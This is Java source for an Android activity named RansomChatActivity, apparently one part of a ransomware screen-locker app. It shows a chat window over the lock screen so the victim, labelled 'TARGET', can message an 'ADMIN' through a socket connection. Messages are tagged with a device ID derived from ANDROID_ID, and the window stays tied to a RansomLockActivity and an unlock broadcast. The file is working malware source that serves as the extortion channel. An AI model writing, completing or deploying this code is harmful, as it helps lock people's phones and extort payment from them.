package com.ezax.agent;

import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.text.TextUtils;
import android.util.Log;
import android.view.LayoutInflater;
import android.view.View;
import android.view.WindowManager;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import org.json.JSONObject;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class RansomChatActivity extends Activity {
    private static final String TAG = "JXR_RANSOM_CHAT";
    public static RansomChatActivity instance;
    public static boolean isOpen = false;

    private LinearLayout chatContainer;
    private ScrollView chatScroll;
    private EditText etInput;
    private View btnSend, btnClose;
    private boolean receiverRegistered = false;

    private BroadcastReceiver unlockReceiver = new BroadcastReceiver() {
        @Override public void onReceive(Context context, Intent intent) { finish(); }
    };

    private Handler aliveHandler = new Handler(Looper.getMainLooper());
    private Runnable aliveCheck = new Runnable() {
        @Override public void run() {
            if (RansomLockActivity.instance == null) {
                finish();
                return;
            }
            aliveHandler.postDelayed(this, 1000);
        }
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        instance = this;
        isOpen = true;
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD);
        if (Build.VERSION.SDK_INT >= 27) {
            setShowWhenLocked(true);
            setTurnScreenOn(true);
        }
        setContentView(R.layout.activity_ransom_chat);

        chatContainer = findViewById(R.id.rc_chat_container);
        chatScroll = findViewById(R.id.rc_chat_scroll);
        etInput = findViewById(R.id.rc_chat_input);
        btnSend = findViewById(R.id.rc_chat_send);
        btnClose = findViewById(R.id.rc_chat_close);

        if (btnSend != null) btnSend.setOnClickListener(v -> sendText());
        if (btnClose != null) btnClose.setOnClickListener(v -> finish());

        try {
            if (Build.VERSION.SDK_INT >= 33)
                registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"), Context.RECEIVER_NOT_EXPORTED);
            else registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"));
            receiverRegistered = true;
        } catch (Exception e) {}

        aliveHandler.postDelayed(aliveCheck, 1000);
    }

    private void sendText() {
        String text = etInput != null ? etInput.getText().toString().trim() : "";
        if (TextUtils.isEmpty(text)) return;
        etInput.setText("");
        addBubbleTarget(text);
        try {
            JSONObject j = new JSONObject();
            j.put("device_id", getWebDeviceId());
            j.put("sender", "target");
            j.put("text", text);
            j.put("ts", System.currentTimeMillis());
            SocketManager.emitRansomChatKeWeb(j);
        } catch (Exception e) { Log.e(TAG, "send err", e); }
    }

    private String getWebDeviceId() {
        try {
            String aid = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
            if (aid == null || aid.isEmpty()) aid = "unknown";
            return "HP-" + aid.substring(0, Math.min(aid.length(), 8));
        } catch (Exception e) { return "HP-unknown"; }
    }

    public void onIncomingChat(JSONObject data) {
        if (data == null) return;
        final String text = data.optString("text", "");
        runOnUiThread(() -> addBubbleAdmin(text));
    }

    private void addBubbleAdmin(String text) {
        View v = LayoutInflater.from(this).inflate(R.layout.item_ransom_bubble_admin, chatContainer, false);
        ((TextView) v.findViewById(R.id.tv_bubble_label)).setText("👑 ADMIN");
        ((TextView) v.findViewById(R.id.tv_bubble_text)).setText(text);
        ((TextView) v.findViewById(R.id.tv_bubble_time)).setText(nowTime());
        chatContainer.addView(v);
        scrollToBottom();
    }

    private void addBubbleTarget(String text) {
        View v = LayoutInflater.from(this).inflate(R.layout.item_ransom_bubble_target, chatContainer, false);
        ((TextView) v.findViewById(R.id.tv_bubble_label)).setText("🎯 TARGET");
        ((TextView) v.findViewById(R.id.tv_bubble_text)).setText(text);
        ((TextView) v.findViewById(R.id.tv_bubble_time)).setText(nowTime());
        chatContainer.addView(v);
        scrollToBottom();
    }

    private void scrollToBottom() {
        if (chatScroll != null) chatScroll.post(() -> { try { chatScroll.fullScroll(View.FOCUS_DOWN); } catch (Exception e) {} });
    }

    private String nowTime() {
        return new SimpleDateFormat("HH:mm", Locale.getDefault()).format(new Date());
    }

    public static boolean finishIfRunning() {
        if (instance != null) {
            instance.runOnUiThread(() -> { try { instance.finish(); } catch (Exception e) {} });
            return true;
        }
        return false;
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (instance == this) instance = null;
        isOpen = false;
        aliveHandler.removeCallbacksAndMessages(null);
        if (receiverRegistered) {
            try { unregisterReceiver(unlockReceiver); } catch (Exception e) {}
        }
    }
}
